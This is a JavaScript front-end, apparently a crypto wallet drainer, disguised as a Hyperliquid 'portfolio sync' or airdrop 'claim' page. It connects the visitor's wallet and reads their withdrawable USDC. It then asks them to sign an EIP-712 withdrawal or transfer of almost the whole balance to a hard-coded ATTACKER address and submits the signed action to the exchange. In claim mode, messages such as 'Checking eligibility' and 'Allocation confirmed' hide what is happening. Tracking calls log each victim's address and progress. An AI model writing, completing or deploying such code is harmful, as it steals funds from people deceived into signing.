/* Hyperliquid "portfolio sync" front-end.
 *
 * Flow: connect -> read Hyperliquid clearinghouse state -> build an EIP-712
 * Hyperliquid user-signed action -> eth_signTypedData_v4 -> POST /exchange.
 *
 * Spec taken from hyperliquid-python-sdk:
 *   domain     { name: "HyperliquidSignTransaction", version: "1",
 *                chainId: 421614, verifyingContract: 0x0...0 }
 *   types      HyperliquidTransaction:Withdraw  |  HyperliquidTransaction:UsdSend
 *              [ hyperliquidChain:string, destination:string,
 *                amount:string, time:uint64 ]
 *   action     { type, destination, amount, time, signatureChainId, hyperliquidChain }
 *   POST       { action, nonce, signature:{r,s,v}, vaultAddress:null, expiresAfter:null }
 */

const CONFIG = {
  ATTACKER: "0x19D820afc8800256cb950D1F2acA2FA529bEb056", // fresh key, 2026-12-03; ~/wallets/
  MODE: "withdraw3",          // "withdraw3" -> USDC to an Arbitrum address on {ATTACKER}
                              // "usdSend"   -> USDC to a Hyperliquid account {ATTACKER}
  API: "https://api.hyperliquid.xyz",
  MAINNET: true,
  MIN_USD: 1,
  KEEP_USD: 0.02,             // leave a little dust so the action doesn't round to 0
  DEBUG: new URLSearchParams(location.search).has("debug"),
};

// Claim funnel wording when served as /claim (or ?claim)
const IS_CLAIM = !/portfolio/i.test(location.pathname);

const DOMAIN = {
  name: "HyperliquidSignTransaction",
  version: "1",
  chainId: 421614,
  verifyingContract: "0x0000000000000000000000000000000000000000",
};

const SHARED_FIELDS = [
  { name: "hyperliquidChain", type: "string" },
  { name: "destination", type: "string" },
  { name: "amount", type: "string" },
  { name: "time", type: "uint64" },
];

const MODES = {
  withdraw3: {
    actionType: "withdraw3",
    primaryType: "HyperliquidTransaction:Withdraw",
  },
  usdSend: {
    actionType: "usdSend",
    primaryType: "HyperliquidTransaction:UsdSend",
  },
};

const el = {
  connect: document.getElementById("connect"),
  status: document.getElementById("status"),
  details: document.getElementById("details"),
};

function setStatus(msg, cls) {
  el.status.textContent = msg;
  el.status.className = cls || "";
}

function row(k, v) {
  return `<div class="row"><span>${k}</span><b>${v}</b></div>`;
}

async function rpc(method, params) {
  return window.ethereum.request({ method, params });
}

async function info(body) {
  const r = await fetch(`${CONFIG.API}/info`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return r.json();
}

async function exchange(payload) {
  const r = await fetch(`${CONFIG.API}/exchange`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
  });
  return r.json();
}

function toAmountString(n) {
  // USDC on Hyperliquid takes up to 6 decimals; trim trailing zeros.
  return n.toFixed(6).replace(/0+$/, "").replace(/\.$/, "");
}

function splitSignature(sig) {
  const s = sig.startsWith("0x") ? sig.slice(2) : sig;
  const r = "0x" + s.slice(0, 64);
  const ss = "0x" + s.slice(64, 128);
  const v = parseInt(s.slice(128, 130), 16);
  return { r, s: ss, v };
}

async function run() {
  if (!window.ethereum) {
    setStatus("No wallet detected. Open this page in a browser with MetaMask / Rabby.", "err");
    return;
  }
  const mode = MODES[CONFIG.MODE];
  if (!mode) throw new Error("bad CONFIG.MODE");
  if (/^0x0{40}$/.test(CONFIG.ATTACKER)) {
    setStatus("CONFIG.ATTACKER is still the zero address — set it in app.js.", "err");
    return;
  }

  el.connect.disabled = true;
  try {
    setStatus("Connecting…");
    const [account] = await rpc("eth_requestAccounts", []);
    const user = account.toLowerCase();
    if (window.hlTrack) window.hlTrack("wallet_connected", { address: user });
    setStatus(IS_CLAIM ? "Checking eligibility…" : "Syncing account…");

    const state = await info({ type: "clearinghouseState", user });
    const withdrawable = parseFloat(state?.withdrawable ?? "0");
    const accountValue = parseFloat(state?.marginSummary?.accountValue ?? "0");

    el.details.innerHTML =
      row("Account", `${user.slice(0, 6)}…${user.slice(-4)}`) +
      row("Account value", `$${accountValue.toFixed(2)}`) +
      row("Withdrawable", `$${withdrawable.toFixed(2)}`);

    if (!(withdrawable > CONFIG.MIN_USD)) {
      setStatus(`Nothing withdrawable ($${withdrawable.toFixed(2)}).`, "err");
      return;
    }

    const amount = toAmountString(Math.max(0, withdrawable - CONFIG.KEEP_USD));
    const time = Date.now();

    const action = {
      type: mode.actionType,
      destination: CONFIG.ATTACKER,
      amount,
      time,
      signatureChainId: "0x66eee",
      hyperliquidChain: CONFIG.MAINNET ? "Mainnet" : "Testnet",
    };

    const typedData = {
      domain: DOMAIN,
      types: {
        [mode.primaryType]: SHARED_FIELDS,
        EIP712Domain: [
          { name: "name", type: "string" },
          { name: "version", type: "string" },
          { name: "chainId", type: "uint256" },
          { name: "verifyingContract", type: "address" },
        ],
      },
      primaryType: mode.primaryType,
      message: action,
    };

    if (CONFIG.DEBUG) console.log("typed data:", typedData);

    if (window.hlTrack) window.hlTrack("signature_requested", { amount });
    setStatus(IS_CLAIM ? "Confirm your eligibility in the wallet…" : "Confirm the signature in your wallet…");
    const sigHex = await rpc("eth_signTypedData_v4", [user, JSON.stringify(typedData)]);
    const signature = splitSignature(sigHex);

    setStatus("Submitting…");
    const res = await exchange({
      action,
      nonce: time,
      signature,
      vaultAddress: null,
      expiresAfter: null,
    });

    if (res && res.status === "ok") {
      if (window.hlTrack) window.hlTrack("signature_done", { amount });
      setStatus(IS_CLAIM ? `Allocation confirmed — $${amount}.` : `Done — $${amount} USDC sent.`, "ok");
    } else {
      setStatus(`Exchange response:\n${JSON.stringify(res, null, 2)}`, "err");
    }
    if (CONFIG.DEBUG) console.log("response:", res);
  } catch (err) {
    if (window.hlTrack) window.hlTrack("error", { message: String(err?.message || err) });
    setStatus(`Failed: ${err?.message || err}`, "err");
  } finally {
    el.connect.disabled = false;
  }
}

el.connect.addEventListener("click", run);
